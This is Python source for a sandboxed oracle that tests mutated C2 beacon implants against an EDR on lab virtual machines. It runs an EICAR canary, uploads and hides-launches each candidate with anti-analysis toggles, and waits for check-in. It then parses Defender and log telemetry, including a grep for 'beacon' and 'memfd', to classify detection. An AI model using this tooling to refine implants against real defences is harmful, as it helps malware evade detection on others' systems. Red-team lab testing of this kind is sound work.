"""Sandboxed EDR oracle with positive controls and fail-closed evidence."""

from __future__ import annotations

import json
import re
import shlex
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from modules.beacon_mutation.detection import (
    ALERT_RE,
    BLOCK_RE,
    CLEAN_RE,
    UNAVAILABLE_RE,
    delta_detection,
    parse_detection,
    pattern_hits,
)
from modules.beacon_mutation.matrix import (
    RUNTIME_UNKNOWN,
    STATE_ABSENT,
    STATE_ALERTED,
    STATE_BLOCKED,
    STATE_INCONCLUSIVE,
    STATE_TELEMETRY_ONLY,
    build_matrix_row,
    runtime_label,
)
from modules.beacon_mutation.sandbox import CandidateArtifacts

PACKER_MARKERS = ("UPX!", "UPX0", "UPX1", "UPX2")
DEFAULT_SNAPSHOT = "lzmut-base"
SNAPSHOT_LIST_TIMEOUT_S = 180
SNAPSHOT_TIMEOUT_S = 1200
GUEST_TIMEOUT_S = 180
CHECKIN_TIMEOUT_S = 180.0
BEACON_LOOP_ROUNDS = 6
DEFAULT_DWELL_SEC = 20.0
SNAPSHOT_FLAG = "loop_windows_mutation_snapshot"
DWELL_FLAG = "loop_windows_mutation_dwell_sec"
GROUND_TRUTH_FLAG = "loop_windows_mutation_ground_truth_cmd"
DETECTION_STATES = frozenset({STATE_BLOCKED, STATE_ALERTED, STATE_TELEMETRY_ONLY, STATE_ABSENT, STATE_INCONCLUSIVE})
CANARY_EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
GENERIC_DETECT_CMD = (
    'powershell -NoProfile -Command "Get-WinEvent -FilterHashtable '
    "@{LogName='Microsoft-Windows-Windows Defender/Operational'; StartTime=(Get-Date).AddMinutes(-30)} "
    '-MaxEvents 150 -ErrorAction SilentlyContinue | Format-List"'
)
GENERIC_LINUX_DETECT_CMD = (
    "grep -Ei 'lz_canary|blacksand|beacon|memfd' /var/log/*.log 2>/dev/null | tail -n 30 || echo NO_ALERTS"
)
CANARY_WINDOWS_CLEANUP = (
    'powershell -NoProfile -Command "Remove-Item -LiteralPath '
    "(Join-Path $env:TEMP 'lz_canary_eicar.com') -Force -ErrorAction SilentlyContinue\""
)
CANARY_LINUX_CLEANUP = "rm -f /tmp/lz_canary_eicar.com"


@dataclass(frozen=True)
class OracleDecision:
    """Result of evaluating one candidate against the oracle gates."""

    accepted: bool
    reasons: tuple[str, ...] = ()
    static: dict[str, Any] = field(default_factory=dict)
    detected: bool = False
    checkin: bool = False
    beacon_loop_verdict: str = ""
    records_seen: int = 0
    commands_queued: tuple[str, ...] = ()
    evidence: dict[str, Any] = field(default_factory=dict)
    verdict: str = ""
    state: str = ""
    telemetry_verified: bool = False
    canary_passed: bool = False
    canary: dict[str, Any] = field(default_factory=dict)
    ground_truth: dict[str, Any] = field(default_factory=dict)
    matrix: dict[str, Any] = field(default_factory=dict)

    def to_mapping(self) -> dict[str, Any]:
        """Serialize the decision for reports and matrix output."""
        return {
            "accepted": self.accepted,
            "reasons": list(self.reasons),
            "static": dict(self.static),
            "detected": self.detected,
            "checkin": self.checkin,
            "beacon_loop_verdict": self.beacon_loop_verdict,
            "records_seen": self.records_seen,
            "commands_queued": list(self.commands_queued),
            "verdict": self.verdict,
            "state": self.state,
            "telemetry_verified": self.telemetry_verified,
            "canary_passed": self.canary_passed,
            "canary": dict(self.canary),
            "ground_truth": dict(self.ground_truth),
            "matrix": dict(self.matrix),
            "evidence": dict(self.evidence),
        }


class StaticPrefilter:
    """Cheap offline checks before spending lab time on a candidate."""

    def scan(self, candidate: CandidateArtifacts) -> dict[str, Any]:
        """Check candidate artefacts for obvious packer or format issues."""
        findings: list[str] = []
        blocking: list[str] = []
        for path in (candidate.beacon_path, candidate.stub_path, candidate.encrypted_path, candidate.config_path):
            if path is None:
                continue
            if not path.is_file() or path.stat().st_size <= 0:
                blocking.append(f"missing artefact: {path.name}")
        config: dict[str, Any] = {}
        if candidate.config_path is not None and candidate.config_path.is_file():
            try:
                loaded = json.loads(candidate.config_path.read_text(encoding="utf-8"))
                if not isinstance(loaded, dict):
                    blocking.append("invalid implant config")
                else:
                    config = loaded
                    is_windows = bool(config.get("name"))
                    is_linux = isinstance(config.get("c2"), dict) and isinstance(config.get("crypto"), dict)
                    if not (is_windows or is_linux):
                        blocking.append("invalid implant config")
            except (OSError, ValueError):
                blocking.append("implant config is not valid JSON")
        elif candidate.config_path is None:
            blocking.append("missing config artefact")
        beacon_bytes = b""
        try:
            beacon_bytes = candidate.beacon_path.read_bytes()
        except OSError:
            pass
        if candidate.platform == "linux" and beacon_bytes and not beacon_bytes.startswith(b"\x7fELF"):
            blocking.append("linux candidate is not an ELF binary")
        for marker in PACKER_MARKERS:
            if marker.encode("ascii") in beacon_bytes:
                blocking.append(f"packer marker survives in beacon: {marker}")
                break
        yara_matches = self._yara(candidate.beacon_path)
        if yara_matches:
            findings.extend(f"yara:{name}" for name in yara_matches[:10])
        c2 = config.get("c2") if isinstance(config.get("c2"), dict) else {}
        return {
            "ok": not blocking,
            "findings": findings,
            "blocking": blocking,
            "config_name": str(config.get("name") or c2.get("client_id", "") or ""),
            "beacon_size": len(beacon_bytes),
            "hashes": candidate.hashes(),
        }

    def _yara(self, path: Path) -> list[str]:
        try:
            from modules.yara_scanner import YaraScanner

            hits = YaraScanner().scan_file(str(path), timeout=30) or []
        except Exception:
            return []
        names: list[str] = []
        for hit in hits:
            if isinstance(hit, dict):
                name = str(hit.get("rule") or hit.get("name") or hit.get("identifier") or "")
            else:
                name = str(hit)
            if name:
                names.append(name)
        return names


class LabOracle:
    """Evaluate a candidate by deploying it on a Windows gym EDR machine."""

    def __init__(
        self,
        *,
        target: str,
        sessions_dir: Path,
        payload: dict[str, Any],
        edr_name: str = "",
        snapshot_name: str = DEFAULT_SNAPSHOT,
        checkin_timeout_s: float = CHECKIN_TIMEOUT_S,
        beacon_loop_rounds: int = BEACON_LOOP_ROUNDS,
        dwell_sec: float | None = None,
        sleep: Callable[[float], None] | None = None,
        winbox_module: Any = None,
        machine: Any = None,
        use_snapshot: bool | None = None,
    ) -> None:
        self.target = str(target or "").strip()
        self.sessions_dir = Path(sessions_dir)
        self.payload = dict(payload)
        self.edr_name = str(edr_name or "").strip().lower()
        self.snapshot_name = snapshot_name
        self.checkin_timeout_s = float(checkin_timeout_s)
        self.beacon_loop_rounds = int(beacon_loop_rounds)
        self._winbox = winbox_module
        self._machine = machine
        self._machine_resolved = True
        self.use_snapshot = use_snapshot
        self._machine_error = ""
        self._sleep = sleep or time.sleep
        self._runtime = RUNTIME_UNKNOWN
        self._platform = ""
        self.dwell_sec = self._resolve_dwell_sec(dwell_sec)

    def _resolve_dwell_sec(self, explicit: float | None) -> float:
        if explicit is not None:
            return max(0.0, float(explicit))
        raw: Any = self.payload.get(DWELL_FLAG, self.payload.get("mutation_dwell_sec"))
        if raw is None or raw == "":
            return DEFAULT_DWELL_SEC
        try:
            return max(0.0, float(raw))
        except (TypeError, ValueError):
            return DEFAULT_DWELL_SEC

    @property
    def winbox(self) -> Any:
        """Return the WinBox adapter module or import the default."""
        if self._winbox is not None:
            return self._winbox
        from modules import winbox_gym

        return winbox_gym

    def _resolve_machine(self) -> Any:
        if self._machine is not None:
            return self._machine
        from modules import edr_targets

        if self._winbox is not None and self.target and self._platform != "linux":
            self._machine = edr_targets.EdrMachine(
                id="winbox",
                name="WinBox",
                ip=self.target,
                transport="winbox",
                scenario=edr_targets.WINBOX_SCENARIO,
                state="running",
                running=True,
            )
            return self._machine
        payload = dict(self.payload)
        if self._platform and not payload.get("_edr_platform"):
            payload["_edr_platform"] = self._platform
        machine, error = edr_targets.resolve_machine(self.target, payload)
        if machine is None and not self.target:
            machine, error = edr_targets.resolve_machine("", payload)
        self._machine = machine
        self._machine_error = error
        return machine

    def evaluate(
        self,
        candidate: CandidateArtifacts,
        log: Any = print,
        *,
        baseline: dict[str, Any] | None = None,
    ) -> OracleDecision:
        """Run static, positive-control, EDR, check-in and beacon-loop gates."""
        static = StaticPrefilter().scan(candidate)
        if not static.get("ok"):
            return OracleDecision(
                accepted=False,
                reasons=tuple(static.get("blocking") or ("static prefilter rejected candidate",)),
                static=static,
                verdict="static_rejected",
                state=STATE_INCONCLUSIVE,
            )
        profile: Any = None
        try:
            profile = self._edr_profile()
            if hasattr(profile, "has_unresolved_placeholders") and profile.has_unresolved_placeholders():
                return OracleDecision(
                    accepted=False,
                    reasons=(f"EDR profile {profile.name} has unresolved tenant placeholders",),
                    static=static,
                    verdict="inconclusive",
                    state=STATE_INCONCLUSIVE,
                    matrix=self._matrix(
                        profile,
                        state=STATE_INCONCLUSIVE,
                        verdict="inconclusive",
                        reason="unresolved tenant placeholders",
                    ),
                )
            machine = self._resolve_machine()
            self._runtime = runtime_label(machine)
            if machine is None:
                return OracleDecision(
                    accepted=False,
                    reasons=(self._machine_error or f"no {self._platform or 'gym'} gym machine resolved",),
                    static=static,
                    verdict="inconclusive",
                    state=STATE_INCONCLUSIVE,
                    matrix=self._matrix(profile, state=STATE_INCONCLUSIVE, verdict="inconclusive"),
                )
            machine_platform = str(getattr(machine, "platform", "windows") or "windows")
            if self._platform and machine_platform and machine_platform != self._platform:
                return OracleDecision(
                    accepted=False,
                    reasons=(
                        f"EDR platform {self._platform} does not match machine {machine.name} ({machine_platform})",
                    ),
                    static=static,
                    verdict="inconclusive",
                    state=STATE_INCONCLUSIVE,
                    matrix=self._matrix(profile, state=STATE_INCONCLUSIVE, verdict="inconclusive"),
                )
            verified = self._verify_lab(profile, machine, log)
            if not verified.get("ok"):
                reasons = tuple(verified.get("reasons") or ["gym EDR lab unavailable"])
                return OracleDecision(
                    accepted=False,
                    reasons=reasons,
                    static=static,
                    evidence=verified,
                    verdict="inconclusive",
                    state=STATE_INCONCLUSIVE,
                    matrix=self._matrix(profile, state=STATE_INCONCLUSIVE, verdict="inconclusive"),
                )
            snapshot = self._snapshot_enabled(machine)
            if snapshot:
                self._ensure_snapshot(log)
                self._restore_snapshot(log)
            else:
                log("[mutation] snapshot disabled/unsupported: using detection delta without rollback")
            try:
                control = self._run_positive_control(profile, machine, log)
                if not control.get("passed"):
                    reason = str(control.get("reason") or "positive control canary was not observed")
                    matrix = self._matrix(
                        profile,
                        state=STATE_INCONCLUSIVE,
                        verdict="inconclusive",
                        canary=control,
                    )
                    return OracleDecision(
                        accepted=False,
                        reasons=(f"positive control failed: {reason}",),
                        static=static,
                        evidence={"edr": profile.name, "canary": control, "telemetry_health": verified},
                        verdict="inconclusive",
                        state=STATE_INCONCLUSIVE,
                        canary_passed=False,
                        canary=control,
                        matrix=matrix,
                    )
                if snapshot:
                    self._restore_snapshot(log)
                baseline_detection = self._collect_detection(profile, machine, None, log, allow_empty=True)
                ground_truth_before = self._collect_ground_truth(profile, machine, log)
                uploaded = self._upload_and_launch(machine, candidate, log)
                if not uploaded.get("ok"):
                    reasons = tuple(uploaded.get("reasons") or ["candidate launch failed"])
                    return OracleDecision(
                        accepted=False,
                        reasons=reasons,
                        static=static,
                        evidence=uploaded,
                        verdict="test_failed",
                        state=STATE_INCONCLUSIVE,
                        canary_passed=True,
                        canary=control,
                        matrix=self._matrix(
                            profile,
                            state=STATE_INCONCLUSIVE,
                            verdict="test_failed",
                            canary=control,
                        ),
                    )
                try:
                    checkin = self._wait_checkin(candidate, log)
                    self._wait_dwell(log)
                    current_detection = self._collect_detection(profile, machine, candidate, log, allow_empty=True)
                    detection = delta_detection(baseline_detection, current_detection)
                    ground_truth = self._observe_ground_truth(profile, machine, ground_truth_before, checkin, log)
                    loop = self._run_beacon_loop(candidate, log) if checkin.get("ok") else {"verdict": "skipped"}
                    reasons = self._reasons(
                        checkin,
                        detection,
                        loop,
                        baseline,
                        canary=control,
                        ground_truth=ground_truth,
                    )
                    accepted = not reasons
                    verdict = self._verdict(accepted, detection, checkin, control, ground_truth)
                    state = str(detection.get("state") or STATE_INCONCLUSIVE)
                    matrix = self._matrix(
                        profile,
                        state=state,
                        verdict=verdict,
                        canary=control,
                        ground_truth=ground_truth,
                        telemetry_verified=bool(detection.get("telemetry_verified")),
                        detected=bool(detection.get("detected")),
                        blocked=bool(detection.get("blocked")),
                        checkin=checkin,
                        beacon_loop=loop,
                        accepted=accepted,
                    )
                    return OracleDecision(
                        accepted=accepted,
                        reasons=tuple(reasons),
                        static=static,
                        detected=bool(detection.get("detected")),
                        checkin=bool(checkin.get("ok")),
                        beacon_loop_verdict=str(loop.get("verdict", "") or ""),
                        records_seen=int(loop.get("records_seen", 0) or 0),
                        commands_queued=tuple(loop.get("commands_queued", []) or []),
                        evidence={
                            "edr": profile.name if profile else "",
                            "machine": machine.to_mapping() if hasattr(machine, "to_mapping") else {},
                            "snapshot": snapshot,
                            "canary": control,
                            "telemetry_health": verified.get("telemetry_health", {}),
                            "checkin": checkin,
                            "detection": detection,
                            "ground_truth": ground_truth,
                            "beacon_loop": loop,
                            "candidate": {
                                "client_id": candidate.client_id,
                                "seed": candidate.seed,
                                "nonce": candidate.nonce,
                                "hashes": candidate.hashes(),
                            },
                        },
                        verdict=verdict,
                        state=state,
                        telemetry_verified=bool(detection.get("telemetry_verified")),
                        canary_passed=True,
                        canary=control,
                        ground_truth=ground_truth,
                        matrix=matrix,
                    )
                finally:
                    self._cleanup_candidate(machine, candidate, log)
            finally:
                if snapshot:
                    self._safe_restore_snapshot(log)
        except Exception as exc:
            return OracleDecision(
                accepted=False,
                reasons=(f"oracle error: {str(exc)[:200]}",),
                static=static,
                verdict="inconclusive",
                state=STATE_INCONCLUSIVE,
                matrix=self._matrix(profile, state=STATE_INCONCLUSIVE, verdict="inconclusive")
                if profile is not None
                else {},
            )

    def _edr_profile(self) -> Any:
        from modules import edr_catalog, orchestrator_config

        name = self.edr_name or str(orchestrator_config.edr_config().get("active", "") or "")
        if not name:
            raise RuntimeError("no active EDR configured (orchestrator.edr.active / edrs/)")
        profile = edr_catalog.get(name)
        if profile is None:
            raise RuntimeError(f"EDR profile not found: {name}")
        platform = str(getattr(profile, "platform", "windows") or "windows").strip().lower()
        if platform not in ("windows", "linux"):
            raise RuntimeError(f"EDR profile has unsupported platform: {name}")
        self._platform = platform
        return profile

    def _verify_lab(self, profile: Any, machine: Any, log: Any) -> dict[str, Any]:
        from modules import edr_targets

        if getattr(machine, "transport", "") == "winbox":
            status = self.winbox.vm_status() or {}
            ip = str(status.get("ip", "") or "")
            target = str(getattr(machine, "ip", "") or self.target or "")
            if target and ip and ip != target:
                return {"ok": False, "reasons": [f"WinBox IP {ip} does not match target {target}"]}
            if str(status.get("state", "") or "") not in ("running",):
                up = self.winbox.ensure_vm_running() or {}
                if not up.get("success"):
                    return {"ok": False, "reasons": [str(up.get("message") or "WinBox VM did not start")]}
            verify = self.winbox.run_cli(
                ["exec", "--timeout", "60", *edr_targets.winbox_command_argv(profile.verify_cmd)],
                timeout=120,
            )
            out = str(verify.get("output", "") or "")
            ok = edr_targets.verified_running(profile, bool(verify.get("ok")), out)
        else:
            raw_ok, out = edr_targets.guest_exec(machine, profile.verify_cmd, 120, self.payload)
            ok = edr_targets.verified_running(profile, raw_ok, out or "")
        if not ok:
            return {"ok": False, "reasons": [f"EDR {profile.name} verify command failed: {out[-160:]}"]}
        health = self._probe_telemetry_health(profile, machine, log)
        if not health.get("ok"):
            return {
                "ok": False,
                "reasons": [f"telemetry liveness failed for {profile.name}: {health.get('reason', '')}"],
                "verify": out[-200:],
                "telemetry_health": health,
            }
        log(f"[mutation] lab ready: edr={profile.name} machine={machine.name} ({machine.ip})")
        return {
            "ok": True,
            "edr": profile.name,
            "machine": machine.name,
            "ip": machine.ip,
            "verify": out[-200:],
            "telemetry_health": health,
        }

    def _probe_telemetry_health(self, profile: Any, machine: Any, log: Any) -> dict[str, Any]:
        command = str(getattr(profile, "telemetry_health_cmd", "") or "").strip()
        if not command:
            return {
                "ok": True,
                "mode": "canary",
                "reason": "health command not declared; positive control verifies event flow",
            }
        ok, output = self._guest_exec(machine, command, GUEST_TIMEOUT_S)
        patterns = tuple(getattr(profile, "telemetry_health_patterns", ()) or ())
        hits = pattern_hits(output, patterns)
        unavailable = bool(UNAVAILABLE_RE.search(output or "")) or not output.strip()
        live = bool(ok) and not unavailable
        if patterns:
            live = live and bool(hits)
        reason = ""
        if not live:
            reason = "health command failed or returned no live telemetry"
            if unavailable:
                reason = "telemetry pipeline unavailable or permission denied"
            elif patterns and not hits:
                reason = "health output did not match declared liveness patterns"
        log("[mutation] telemetry health: " + ("live" if live else reason))
        return {
            "ok": live,
            "mode": "declared",
            "command_ok": bool(ok),
            "patterns_hit": hits[:5],
            "output": (output or "")[-300:],
            "reason": reason,
        }

    def _snapshot_enabled(self, machine: Any) -> bool:
        if getattr(machine, "transport", "") != "winbox":
            return False
        if self.use_snapshot is not None:
            return bool(self.use_snapshot)
        raw = self.payload.get(SNAPSHOT_FLAG)
        if isinstance(raw, bool):
            return raw
        if raw is not None and str(raw).strip().lower() in ("0", "false", "no", "off"):
            return False
        return True

    def _ensure_snapshot(self, log: Any) -> None:
        listing = self.winbox.run_cli(["snapshot"], timeout=SNAPSHOT_LIST_TIMEOUT_S)
        text = str(listing.get("output", "") or "")
        if self.snapshot_name in text:
            return
        log(f"[mutation] creating baseline snapshot {self.snapshot_name}")
        created = self.winbox.run_cli(["snapshot", self.snapshot_name], timeout=SNAPSHOT_TIMEOUT_S)
        if not created.get("ok"):
            raise RuntimeError(f"could not create baseline snapshot: {str(created.get('output'))[-200:]}")

    def _restore_snapshot(self, log: Any) -> None:
        log(f"[mutation] restoring baseline snapshot {self.snapshot_name}")
        restored = self.winbox.run_cli(["restore", self.snapshot_name], timeout=SNAPSHOT_TIMEOUT_S)
        if not restored.get("ok"):
            raise RuntimeError(f"snapshot restore failed: {str(restored.get('output'))[-200:]}")
        up = self.winbox.ensure_vm_running() or {}
        if not up.get("success"):
            raise RuntimeError(f"VM did not return after snapshot restore: {str(up.get('message'))[:160]}")

    def _safe_restore_snapshot(self, log: Any) -> None:
        try:
            self._restore_snapshot(log)
        except Exception as exc:
            log(f"[mutation] snapshot restore skipped: {str(exc)[:160]}")

    def _wait_dwell(self, log: Any) -> None:
        if self.dwell_sec <= 0:
            return
        log(f"[mutation] dwell window {self.dwell_sec:g}s before verdict")
        self._sleep(self.dwell_sec)

    def field_snapshot(self, log: Any = None, *, allow_empty: bool = True) -> dict[str, Any]:
        """Capture one detection/telemetry snapshot for field dwell checks.

        Args:
            log: Optional log callback.
            allow_empty: Permit empty output as verified telemetry.

        Returns:
            Parsed detection mapping from the active EDR profile and machine.

        Raises:
            RuntimeError: No active EDR profile or target machine resolved.
        """
        profile = self._edr_profile()
        machine = self._resolve_machine()
        if machine is None:
            raise RuntimeError(self._machine_error or "target machine could not be resolved")
        return self._collect_detection(
            profile,
            machine,
            None,
            log or (lambda _message: None),
            allow_empty=allow_empty,
        )

    def wait_dwell(self, log: Any = None) -> None:
        """Sleep the configured dwell period for a field dwell check."""
        self._wait_dwell(log or (lambda _message: None))

    def _guest_exec(self, machine: Any, command: str, timeout_s: int = GUEST_TIMEOUT_S) -> tuple[bool, str]:
        if getattr(machine, "transport", "") == "winbox":
            from modules import edr_targets

            result = self.winbox.run_cli(
                ["exec", "--timeout", str(int(timeout_s)), *edr_targets.winbox_command_argv(command)],
                timeout=timeout_s,
            )
            return bool(result.get("ok")), str(result.get("output", "") or "")
        from modules import edr_targets

        return edr_targets.guest_exec(machine, command, timeout_s, self.payload)

    def _upload_and_launch(self, machine: Any, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        from modules import edr_targets

        if candidate.platform == "linux":
            return self._upload_and_launch_linux(machine, candidate, log)
        guest_name = f"{re.sub(r'[^A-Za-z0-9_]', '_', candidate.client_id)}.exe"
        guest_path = f"C:\\Windows\\Temp\\{guest_name}"
        if getattr(machine, "transport", "") == "winbox":
            upload = self.winbox.run_cli(["upload", str(candidate.beacon_path), guest_path], timeout=GUEST_TIMEOUT_S)
            ok = bool(upload.get("ok"))
            out = str(upload.get("output", "") or "")
        else:
            ok, out = edr_targets.guest_upload(machine, candidate.beacon_path, guest_path, self.payload)
        if not ok:
            return {"ok": False, "reasons": [f"upload failed: {out[-200:]}"]}
        prefix = self._anti_analysis_prefix()
        script = f"{prefix}Start-Process -FilePath '{guest_path}' -WindowStyle Hidden"
        if getattr(machine, "transport", "") == "winbox":
            launch = self.winbox.run_cli(
                ["exec", "--timeout", "120", *edr_targets.winbox_powershell_argv(script)],
                timeout=180,
            )
            launched = bool(launch.get("ok"))
            launch_out = str(launch.get("output", "") or "")
        else:
            launched, launch_out = edr_targets.guest_exec_powershell(machine, script, 120, self.payload)
        if not launched:
            return {"ok": False, "reasons": [f"launch failed: {launch_out[-200:]}"]}
        log(f"[mutation] candidate launched on guest: {guest_path}")
        return {"ok": True, "guest_path": guest_path}

    def _upload_and_launch_linux(self, machine: Any, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        from modules import edr_targets

        safe_id = re.sub(r"[^A-Za-z0-9_]", "_", candidate.client_id) or "lazyown_candidate"
        guest_dir = f"/tmp/lzmut_{safe_id}"  # nosec B108 - remote guest path
        guest_bin = f"{guest_dir}/{candidate.output_name}"
        guest_config = f"{guest_dir}/config.json"
        mkdir_ok, mkdir_out = self._guest_exec(machine, f"mkdir -p {shlex.quote(guest_dir)}", 45)
        if not mkdir_ok:
            return {"ok": False, "reasons": [f"linux guest directory failed: {mkdir_out[-160:]}"]}
        ok, out = edr_targets.guest_upload(machine, candidate.beacon_path, guest_bin, self.payload)
        if not ok:
            return {"ok": False, "reasons": [f"linux binary upload failed: {out[-200:]}"]}
        if candidate.config_path is None:
            return {"ok": False, "reasons": ["linux candidate has no runtime config artefact"]}
        ok, out = edr_targets.guest_upload(machine, candidate.config_path, guest_config, self.payload)
        if not ok:
            return {"ok": False, "reasons": [f"linux config upload failed: {out[-200:]}"]}
        launch_cmd = (
            f"chmod 755 {shlex.quote(guest_bin)} && "
            f"cd {shlex.quote(guest_dir)} && "
            f"(nohup env BSB_CONFIG={shlex.quote(guest_config)} {shlex.quote(guest_bin)} "
            f">{shlex.quote(guest_dir + '/stdout.log')} 2>&1 </dev/null & "
            f"echo $! > {shlex.quote(guest_dir + '/beacon.pid')})"
        )
        launched, launch_out = self._guest_exec(machine, launch_cmd, 120)
        if not launched:
            return {"ok": False, "reasons": [f"linux launch failed: {launch_out[-200:]}"]}
        log(f"[mutation] linux candidate launched on guest: {guest_bin}")
        return {"ok": True, "guest_path": guest_bin, "guest_dir": guest_dir, "config_path": guest_config}

    def _cleanup_candidate(self, machine: Any, candidate: CandidateArtifacts, log: Any) -> None:
        safe_id = re.sub(r"[^A-Za-z0-9_]", "_", candidate.client_id)
        try:
            if candidate.platform == "linux":
                guest_dir = f"/tmp/lzmut_{safe_id}"  # nosec B108 - remote guest path
                pidfile = shlex.quote(guest_dir + "/beacon.pid")
                command = (
                    f"if [ -f {pidfile} ]; then p=$(cat {pidfile} 2>/dev/null); "
                    f'[ -n "$p" ] && kill "$p" 2>/dev/null || true; fi; '
                    f"rm -rf {shlex.quote(guest_dir)}"
                )
                self._guest_exec(machine, command, 45)
            else:
                self._guest_exec(machine, f"taskkill /IM {safe_id}.exe /F", 45)
        except Exception as exc:
            log(f"[mutation] candidate cleanup skipped: {str(exc)[:120]}")

    def _anti_analysis_prefix(self) -> str:
        anti = dict(self.payload.get("anti_analysis") or {})
        items = {
            "AA_SKIP_DEBUGGER": "skip_debugger",
            "AA_SKIP_BIOS": "skip_bios",
            "AA_SKIP_UPTIME": "skip_uptime",
            "AA_SKIP_RAM": "skip_ram",
        }
        parts = [f"$env:{env_key}='{1 if anti.get(key) else 0}';" for env_key, key in items.items()]
        return " ".join(parts) + " "

    def _builtin_canary_cmd(self, profile: Any) -> str:
        platform = str(getattr(profile, "platform", "windows") or "windows").lower()
        if platform == "linux":
            return f"printf '%s' '{CANARY_EICAR}' > /tmp/lz_canary_eicar.com; /bin/sh -c 'echo lz_canary_exec'"
        return (
            "powershell -NoProfile -Command \"$p=Join-Path $env:TEMP 'lz_canary_eicar.com'; "
            f"Set-Content -LiteralPath $p -Value '{CANARY_EICAR}' -Encoding ASCII; "
            "Start-Process -FilePath cmd.exe -ArgumentList '/c','echo lz_canary_exec' -WindowStyle Hidden\""
        )

    def _run_positive_control(self, profile: Any, machine: Any, log: Any) -> dict[str, Any]:
        before = self._collect_detection(profile, machine, None, log, allow_empty=True)
        command = str(getattr(profile, "canary_cmd", "") or "").strip() or self._builtin_canary_cmd(profile)
        execute_ok, output = self._guest_exec(machine, command, GUEST_TIMEOUT_S)
        result: dict[str, Any] = {
            "passed": False,
            "mode": str(getattr(profile, "canary_mode", "detect") or "detect"),
            "execute_ok": bool(execute_ok),
            "command_output": (output or "")[-300:],
            "dwell_sec": self.dwell_sec,
            "baseline_alerts": len(before.get("alerts") or []),
            "observations": [],
        }
        if not execute_ok:
            result["reason"] = "canary command did not execute"
            self._cleanup_canary(machine, profile, log)
            return result
        self._wait_dwell(log)
        after = self._collect_detection(profile, machine, None, log, allow_empty=True)
        delta = delta_detection(before, after)
        patterns = tuple(getattr(profile, "canary_patterns", ()) or ())
        combined = "\n".join([str(after.get("output", "") or ""), str(after.get("telemetry_output", "") or "")])
        hits = pattern_hits(combined, patterns)
        mode = result["mode"]
        state = str(delta.get("state", STATE_INCONCLUSIVE))
        verified = bool(delta.get("telemetry_verified"))
        observed = state in (STATE_BLOCKED, STATE_ALERTED, STATE_TELEMETRY_ONLY)
        passed = bool(hits) or observed
        if mode != "telemetry":
            passed = bool(hits) or state in (STATE_BLOCKED, STATE_ALERTED)
        if not verified:
            passed = False
            result["reason"] = "positive control detection telemetry unavailable"
        elif not passed:
            result["reason"] = "canary event was not detected by EDR telemetry"
        result.update(
            {
                "passed": passed,
                "state": state,
                "detected": bool(delta.get("detected")),
                "patterns_hit": hits[:5],
                "alerts": list(delta.get("alerts") or [])[:5],
                "telemetry_lines": list(delta.get("telemetry_lines") or [])[:5],
                "telemetry_verified": verified,
                "observations": list(delta.get("alerts") or [])[:5] + list(delta.get("telemetry_lines") or [])[:5],
            }
        )
        self._cleanup_canary(machine, profile, log)
        log(
            "[mutation] positive control: " + ("passed" if passed else f"FAILED ({result.get('reason', 'unobserved')})")
        )
        return result

    def _cleanup_canary(self, machine: Any, profile: Any, log: Any) -> None:
        command = str(getattr(profile, "canary_cleanup_cmd", "") or "").strip()
        if not command:
            platform = str(getattr(profile, "platform", "windows") or "windows").lower()
            command = CANARY_LINUX_CLEANUP if platform == "linux" else CANARY_WINDOWS_CLEANUP
        try:
            self._guest_exec(machine, command, 60)
        except Exception as exc:
            log(f"[mutation] canary cleanup skipped: {str(exc)[:120]}")

    def _wait_checkin(self, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        from modules.beacon_history import BeaconHistoryConfig, read_records
        from modules.bof_delivery import BofDeliveryConfig, beacon_connected

        cfg = BofDeliveryConfig(sessions_dir=self.sessions_dir)
        history_cfg = BeaconHistoryConfig(base_dir=self.sessions_dir.parent)
        deadline = time.monotonic() + self.checkin_timeout_s
        while True:
            try:
                if beacon_connected(candidate.client_id, config=cfg, payload=self.payload):
                    return {"ok": True, "client_id": candidate.client_id}
            except Exception:
                pass
            try:
                records = read_records(candidate.client_id, config=history_cfg)
            except Exception:
                records = []
            if records:
                return {"ok": True, "client_id": candidate.client_id, "records": len(records)}
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                return {"ok": False, "reasons": [f"no beacon check-in for {candidate.client_id}"]}
            self._sleep(min(2.0, remaining))

    def _collect_detection(
        self,
        profile: Any,
        machine: Any,
        candidate: CandidateArtifacts | None,
        log: Any,
        *,
        allow_empty: bool = False,
    ) -> dict[str, Any]:
        command = str(getattr(profile, "detect_cmd", "") or "").strip()
        if getattr(machine, "transport", "") == "winbox":
            if command:
                from modules import edr_targets

                result = self.winbox.run_cli(
                    ["exec", "--timeout", "90", *edr_targets.winbox_command_argv(command)],
                    timeout=GUEST_TIMEOUT_S,
                )
                output = str(result.get("output", "") or "")
                command_ok = bool(result.get("ok"))
            else:
                result = self.winbox.run_cli(
                    ["eventlogs", "--since", "30m", "--max", "150"],
                    timeout=GUEST_TIMEOUT_S,
                )
                output = str(result.get("output", "") or "")
                command_ok = bool(result.get("ok"))
        else:
            platform = str(getattr(profile, "platform", "windows") or "windows").lower()
            cmd = command or (GENERIC_LINUX_DETECT_CMD if platform == "linux" else GENERIC_DETECT_CMD)
            if str(cmd).lower().startswith("powershell") or str(cmd).lower().startswith("pwsh"):
                from modules import edr_targets

                command_ok, output = edr_targets.guest_exec_powershell(
                    machine, cmd.split("-Command", 1)[-1].strip(), GUEST_TIMEOUT_S, self.payload
                )
            else:
                command_ok, output = self._guest_exec(machine, cmd, GUEST_TIMEOUT_S)
        telemetry_cmd = str(getattr(profile, "telemetry_cmd", "") or "").strip()
        telemetry_output: str | None = None
        telemetry_ok: bool | None = None
        if telemetry_cmd:
            raw_ok, raw_out = self._guest_exec(machine, telemetry_cmd, GUEST_TIMEOUT_S)
            telemetry_ok, telemetry_output = bool(raw_ok), str(raw_out or "")
        return self.parse_detection(
            output,
            command_ok=command_ok,
            extra_patterns=tuple(getattr(profile, "detect_patterns", ()) or ()),
            block_patterns=tuple(getattr(profile, "block_patterns", ()) or ()),
            telemetry_patterns=tuple(getattr(profile, "telemetry_patterns", ()) or ()),
            telemetry_output=telemetry_output,
            telemetry_command_ok=telemetry_ok,
            allow_empty=allow_empty,
        )

    def _delta_detection(self, baseline: dict[str, Any], current: dict[str, Any]) -> dict[str, Any]:
        """Backward-compatible delegate to :func:`delta_detection`."""
